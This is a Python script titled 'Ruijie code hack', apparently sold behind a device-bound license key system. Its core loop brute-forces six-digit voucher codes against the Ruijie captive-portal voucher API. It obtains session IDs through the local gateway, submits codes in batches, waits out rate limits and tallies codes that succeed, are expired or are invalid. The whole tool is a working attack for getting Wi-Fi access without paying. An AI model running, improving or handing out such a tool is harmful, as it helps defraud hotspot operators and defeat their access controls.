import re
import sys
import time
import math
import random
import aiohttp
import asyncio
import os
import json
import hmac
import hashlib
import base64
import shutil
import subprocess
import threading
import _thread
from datetime import datetime, date

from rich.console import Console
from rich.layout import Layout
from rich.live import Live
from rich.table import Table
from rich.align import Align
from rich.text import Text

console = Console()

# ==========================================
# 🔐 LICENSE GUARD SYSTEM
# ==========================================
_SECRET = b"666d13e70e703b449557daa5813f5e3f"
EPOCH = date(2020, 1, 1)
ACTIVATE_WINDOW = 3
LIC_FILE = os.path.expanduser("~/.aruthua_license")
ID_FILE = os.path.expanduser("~/.aruthua_id")

RST = "\033[0m"
ANSI_RE = re.compile(r"\033\[[0-9;?]*[A-Za-z]")

def c(code, text, bold=False):
    return f"\033[{'1;' if bold else ''}38;5;{code}m{text}{RST}"

def dim(text):
    return c(244, text)

def vlen(s):
    return len(ANSI_RE.sub("", s))

def center(s, w):
    return " " * max(0, (w - vlen(s)) // 2) + s

LOGO = [("▄▀█", "█▀█"), ("█▀█", "█▀▄"), ("█ █", "█▄█"), ("▀█▀", " █ "), ("█ █", "█▀█"), ("█ █", "█▄█"), ("▄▀█", "█▀█")]
LOGO_BIG = {
    "A": [" ███ ", "█   █", "█████", "█   █", "█   █"],
    "R": ["████ ", "█   █", "████ ", "█  █ ", "█   █"],
    "U": ["█   █", "█   █", "█   █", "█   █", " ███ "],
    "T": ["█████", "  █  ", "  █  ", "  █  ", "  █  "],
    "H": ["█   █", "█   █", "█████", "█   █", "█   █"],
}
WORD = "ARUTHUA"
GRAD = [51, 45, 39, 33, 99, 135, 171]

def logo_lines(w):
    L = []
    if w >= 42:
        for row in range(5):
            line = " ".join(c(GRAD[i], LOGO_BIG[ch][row], True) for i, ch in enumerate(WORD))
            L.append(center(line, w))
    else:
        for row in (0, 1):
            line = " ".join(c(GRAD[i], LOGO[i][row], True) for i in range(len(LOGO)))
            L.append(center(line, w))
    L.append("")
    L.append(center(dim("─── ") + c(250, "Ruijie code hack", True) + dim(" ───"), w))
    L.append(center(c(213, "Owens ", True) + c(51, "@aruthua", True), w))
    L.append("")
    return L

def _sign(dev, payload):
    msg = dev + "|" + json.dumps(payload, sort_keys=True)
    return hmac.new(_SECRET, msg.encode(), hashlib.sha256).hexdigest()

def fmt_dt(ts):
    return datetime.fromtimestamp(ts).strftime("%Y-%m-%d %H:%M")

def device_id():
    try:
        with open(ID_FILE) as f:
            v = f.read().strip()
        if re.fullmatch(r"\d{8,10}", v):
            return v
    except Exception:
        pass
    raw = ""
    try:
        raw = subprocess.run(["settings", "get", "secure", "android_id"], capture_output=True, text=True, timeout=5).stdout.strip()
    except Exception:
        pass
    if re.fullmatch(r"[0-9a-f]{16}", raw):
        n = int(hashlib.sha256(("aruthua:" + raw).encode()).hexdigest(), 16)
    else:
        n = int.from_bytes(os.urandom(8), "big")
    v = str(n % 9000000000 + 1000000000)
    try:
        with open(ID_FILE, "w") as f:
            f.write(v)
    except Exception:
        pass
    return v

def load_license(dev):
    try:
        with open(LIC_FILE) as f:
            d = json.load(f)
        sig = d.pop("sig", "")
        if hmac.compare_digest(sig, _sign(dev, d)):
            return d
    except Exception:
        pass
    return {}

def save_license(dev, d):
    body = {k: v for k, v in d.items() if k != "sig"}
    out = dict(body)
    out["sig"] = _sign(dev, body)
    try:
        with open(LIC_FILE, "w") as f:
            json.dump(out, f)
    except Exception:
        pass

def touch_license(lic, now):
    lic["st"]["last"] = now
    save_license(lic["dev"], lic["st"])

def parse_key(key, dev):
    k = re.sub(r"[^A-Z2-7]", "", key.upper())
    if len(k) != 24:
        return None, "Invalid key format"
    try:
        raw = base64.b32decode(k)
    except Exception:
        return None, "Invalid key format"
    issue = int.from_bytes(raw[:2], "big")
    days = int.from_bytes(raw[2:4], "big")
    tag = hmac.new(_SECRET, f"{dev}:{issue}:{days}".encode(), hashlib.sha256).digest()[:11]
    if days < 1 or not hmac.compare_digest(raw[4:], tag):
        return None, "Key is not valid for this device"
    return (issue, days, hashlib.sha256(k.encode()).hexdigest()[:16]), None

def activate(key, dev, st):
    parsed, err = parse_key(key, dev)
    if err:
        return None, err
    issue, days, kid = parsed
    if kid in st.get("used", []):
        return None, "This key was already used"
    today = (date.today() - EPOCH).days
    if today < issue - 1:
        return None, "Phone date is wrong. Set the correct date."
    if today > issue + ACTIVATE_WINDOW:
        return None, "This key is too old. Ask the owner for a new key."
    now = time.time()
    if now < st.get("last", 0) - 600:
        return None, "Phone date/time was changed. Set the correct time."
    return {
        "start": now,
        "end": now + days * 86400,
        "days": days,
        "last": now,
        "used": st.get("used", []) + [kid],
    }, None

def license_screen(dev, err=None):
    w = max(36, min(shutil.get_terminal_size((44, 24)).columns, 50))
    out = sys.stdout
    out.write("\033[2J\033[H")
    for line in logo_lines(w):
        out.write(line + "\n")
    out.write("\n")
    out.write(center(dim("Device ID  ") + c(226, dev, True), w) + "\n\n")
    if err:
        out.write(center(c(196, "x " + err, True), w) + "\n")
    out.write("\n")
    out.flush()

def license_gate():
    dev = device_id()
    st = load_license(dev)
    err = None
    now = time.time()
    if st.get("end"):
        if now < st.get("last", 0) - 600:
            err = "Phone date/time was changed. Set the correct time."
        elif now > st["end"]:
            err = "License expired on " + fmt_dt(st["end"])
        else:
            lic = {"dev": dev, "end": st["end"], "st": st}
            touch_license(lic, now)
            return lic
    while True:
        license_screen(dev, err)
        try:
            key = input(c(51, "Enter key ", True) + dim("(blank = exit)") + c(51, " > ", True)).strip()
        except (EOFError, KeyboardInterrupt):
            print()
            return None
        if not key:
            return None
        new, err = activate(key, dev, st)
        if not err:
            save_license(dev, new)
            print(c(82, f"\nActivated! {new['days']} day(s), until {fmt_dt(new['end'])}", True))
            time.sleep(1.5)
            return {"dev": dev, "end": new["end"], "st": new}

def watchdog(lic, state):
    while True:
        time.sleep(1)
        now = time.time()
        if now < lic["st"].get("last", 0) - 600:
            state["why"] = "Phone date/time was changed."
        elif now > lic["end"]:
            state["why"] = "License expired."
        if state.get("why"):
            _thread.interrupt_main()
            time.sleep(5)
            sys.stdout.write("\033[?25h\033[?1049l\033[0m\n")
            sys.stdout.flush()
            os._exit(3)
        if now - state["saved"] > 60:
            touch_license(lic, now)
            state["saved"] = now

# ==========================================
# 🚀 HACK LOGIC (From your ruijie.py)
# ==========================================
F = 0
S = 0
R = 0
start = None
N = 1_000_000
a = random.choice([x for x in range(1, N) if math.gcd(x,N) == 1])
b = random.randrange(N)
i = 0
last_status = "Waiting..."
last_code = "----"

async def six():
    global i
    if i >= N:
        return []
    result = [f"{(a*j+b)%N:06d}" for j in range(i, min(i+7, N))]
    i += len(result)
    return result

headers = {
    'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
    'accept-language': 'en-US,en;q=0.9',
    'priority': 'u=0, i',
    'referer': "http://192.168.0.1",
    'sec-ch-ua': '"Chromium";v="148", "Microsoft Edge";v="148", "Not/A)Brand";v="99"',
    'sec-ch-ua-mobile': '?0',
    'sec-ch-ua-platform': '"Android"',
    'sec-fetch-dest': 'document',
    'sec-fetch-mode': 'navigate',
    'sec-fetch-site': 'same-origin',
    'upgrade-insecure-requests': '1',
    'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/148.0.0.0 Safari/537.36 Edg/148.0.0.0',
    'cookie': 'sensorsdata2015jssdkcross=%7B%22distinct_id%22%3A%2219e0ddbd9f2152-0df941f2efc6b08-4c657b58-1327104-19e0ddbd9f3a60%22%2C%22first_id%22%3A%22%22%2C%22props%22%3A%7B%22%24latest_traffic_source_type%22%3A%22%E8%87%AA%E7%84%B6%E6%90%9C%E7%B4%A2%E6%B5%81%E9%87%8F%22%2C%22%24latest_search_keyword%22%3A%22%E6%9C%AA%E5%8F%96%E5%88%B0%E5%80%BC%22%2C%22%24latest_referrer%22%3A%22https%3A%2F%2Fgemini.google.com%2F%22%7D%2C%22identities%22%3A%22eyIkaWRlbnRpdHlfY29va2llX2lkIjoiMTllMGRkYmQ5ZjIxNTItMGRmOTQxZjJlZmM2YjA4LTRjNjU3YjU4LTEzMjcxMDQtMTllMGRkYmQ5ZjNhNjAifQ%3D%3D%22%2C%22history_login_id%22%3A%7B%22name%22%3A%22%22%2C%22value%22%3A%22%22%7D%2C%22%24device_id%22%3A%2219e0ddbd9f2152-0df941f2efc6b08-4c657b58-1327104-19e0ddbd9f3a60%22%7D'
}

async def get_session_id(session):
    global last_status
    try:
        async with session.get("http://192.168.0.1", headers=headers, allow_redirects=True) as request:
            href = await request.text()
            match = re.search("href='(.*?)'</script>", str(href))
            if not match: return False
            url = "https://portal-as.ruijienetworks.com" + match.group(1)
            async with session.get(url, headers=headers) as req:
                response = str(req.url)
                session_id = re.search(r"[?&]sessionId=([a-zA-Z0-9]+)", response)
                if not session_id:
                    return None
                last_status = f"SID: {session_id.group(1)[:8]}..."
                return session_id.group(1)
    except:
        return False
        
async def auth(session, session_id, auth_code):
    global S, F, R, last_status, last_code
    last_code = auth_code
    data = {
        "accessCode": auth_code,
        "sessionId": session_id,
        "apiVersion": 1,
    }
    headers_post = {
        "authority": "portal-as.ruijienetworks.com",
        "accept": "*/*",
        "accept-language": "en-US,en;q=0.9",
        "content-type": "application/json",
        "origin": "https://portal-as.ruijienetworks.com",
        "referer": (
            f"https://portal-as.ruijienetworks.com/download/static/maccauth/src/index.html"
            f"?RES=./../expand/res/mrlev58jlgslg49ervu&IS_EG=0&sessionId={session_id}"
        ),
        "sec-ch-ua": '"Chromium";v="139", "Not;A=Brand";v="99"',
        "sec-ch-ua-mobile": "?1",
        "sec-ch-ua-platform": '"Android"',
        "sec-fetch-dest": "empty",
        "sec-fetch-mode": "cors",
        "sec-fetch-site": "same-origin",
        "user-agent": "Mozilla/5.0 (Linux; Android 12; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36",
    }
    for _ in range(3):
        try:
            async with session.post("https://portal-as.ruijienetworks.com/api/auth/voucher/?lang=en_US", json=data, headers=headers_post) as response:
                body = await response.text()
                if "logonUrl" in body:
                    S += 1
                    last_status = f"SUCCESS: {auth_code}"
                elif "expired" in body:
                    F += 1
                    last_status = f"EXPIRED: {auth_code}"
                elif "Authentication failed" in body:
                    F += 1
                    last_status = f"INVALID: {auth_code}"
                elif "STA" in body:
                    F += 1
                    last_status = f"LIMIT: {auth_code}"
                else:
                    last_status = f"UNKNOWN: {auth_code}"
                return
        except Exception:
            R += 1

async def hack_loop():
    global start
    timeout = aiohttp.ClientTimeout(total=30)
    connector = aiohttp.TCPConnector(limit=10)
    session = aiohttp.ClientSession(timeout=timeout, connector=connector)
    start = time.time()
    
    while True:
        auth_code_list = await six()
        if not auth_code_list:
            break
            
        while True:
            session_id = await get_session_id(session=session)
            if session_id is None:
                last_status = "[!] Session Rate Limit! Waiting 2m..."
                await asyncio.sleep(120)
                continue
            if not session_id:
                continue
            if session_id:
                break
                
        tasks = []
        for auth_code in auth_code_list:
            tasks.append(asyncio.create_task(auth(session=session, session_id=session_id, auth_code=auth_code)))
        await asyncio.gather(*tasks)
        await asyncio.sleep(12)

# ==========================================
# UI LAYOUT
# ==========================================
def make_layout():
    layout = Layout()
    layout.split_column(
        Layout(name="header", size=8),
        Layout(name="live", size=9),
        Layout(name="hits", ratio=1),
    )

    # 1. Header (Logo)
    logo = Text(justify="center")
    logo.append("A", style="bold cyan"); logo.append("R", style="bold deep_sky_blue1")
    logo.append("U", style="bold blue"); logo.append("T", style="bold medium_purple")
    logo.append("H", style="bold purple"); logo.append("U", style="bold magenta")
    logo.append("A", style="bold deep_pink2")
    logo.append("\n\n─── ", style="dim white"); logo.append("Ruijie code hack", style="bold white")
    logo.append(" ───\n", style="dim white"); logo.append("Owens @aruthua", style="bold light_pink1")
    layout["header"].update(Align.center(logo))

    # 2. Live Status
    elapsed = int(time.time() - start) if start else 0
    h, r = divmod(elapsed, 3600)
    m, s = divmod(r, 60)
    
    live_text = Text(justify="left")
    live_text.append("Code     : ", style="bold cyan")
    live_text.append(f"{last_code}\n", style="bold bright_green")
    
    live_text.append("Progress : ", style="bold cyan")
    live_text.append(f"[{F+S:,} | {N:,}]\n", style="bold bright_blue")
    
    live_text.append("Success  : ", style="bold cyan")
    live_text.append(f"{S}\n", style="bold bright_green")
    
    live_text.append("Failed   : ", style="bold cyan")
    live_text.append(f"{F}\n", style="bold bright_red")
    
    live_text.append("Retries  : ", style="bold cyan")
    live_text.append(f"{R}\n", style="bold bright_yellow")
    
    live_text.append("Running  : ", style="bold cyan")
    live_text.append(f"{h:02}h:{m:02}m:{s:02}s\n", style="bold bright_white")
    
    live_text.append("Logs     : ", style="bold cyan")
    live_text.append(f"{last_status}\n", style="bold green")

    layout["live"].update(live_text)

    # 3. Hits Dashboard (Empty for now, as this script doesn't store hits in a list)
    hits_table = Table(show_header=False, expand=True, box=None)
    hits_table.add_column("Code", justify="left", width=25)
    hits_table.add_column("Status", justify="left")
    hits_table.add_row("", "[dim]Codes are printed on screen[/dim]")
    layout["hits"].update(hits_table)
    
    return layout


async def main():
    # 🎨 License Check
    lic = license_gate()
    if not lic:
        sys.exit(1)
        
    lic_state = {"saved": time.time()}
    threading.Thread(target=watchdog, args=(lic, lic_state), daemon=True).start()

    console.clear()
    
    # 🎨 Menu Logo
    logo_main = Text(justify="center")
    logo_main.append("A", style="bold cyan"); logo_main.append("R", style="bold deep_sky_blue1")
    logo_main.append("U", style="bold blue"); logo_main.append("T", style="bold medium_purple")
    logo_main.append("H", style="bold purple"); logo_main.append("U", style="bold magenta")
    logo_main.append("A", style="bold deep_pink2")
    logo_main.append("\n\n─── ", style="dim white"); logo_main.append("Ruijie code hack", style="bold white")
    logo_main.append(" ───\n", style="dim white"); logo_main.append("Owens @aruthua", style="bold light_pink1")
    console.print(Align.center(logo_main))
    console.print()

    # 1. Setup Mode
    console.print("[bold green]Choose Scan Type:[/bold green]")
    console.print("  [bold green]1. NUM (0-9)[/bold green]")
    console.print("  [bold green]2. ENG (a-z)[/bold green]")
    console.print("  [bold green]3. MIX (a-z + 0-9)[/bold green]\n")
    mode_choice = input("👉 ").strip()
    # Note: ruijie.py is hardcoded for 6-digit numeric. We'll just accept the choice
    # but the core logic remains the same as requested.
    
    console.print("[bold green]Starting Hack...[/bold green]")
    
    # Start Hack Logic with Live UI
    hack_task = asyncio.create_task(hack_loop())
    
    try:
        with Live(make_layout(), refresh_per_second=4, screen=True) as live:
            while not hack_task.done():
                live.update(make_layout())
                await asyncio.sleep(0.25)
    except KeyboardInterrupt:
        console.print("\n[red]Scan stopped by user.[/red]")

if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        pass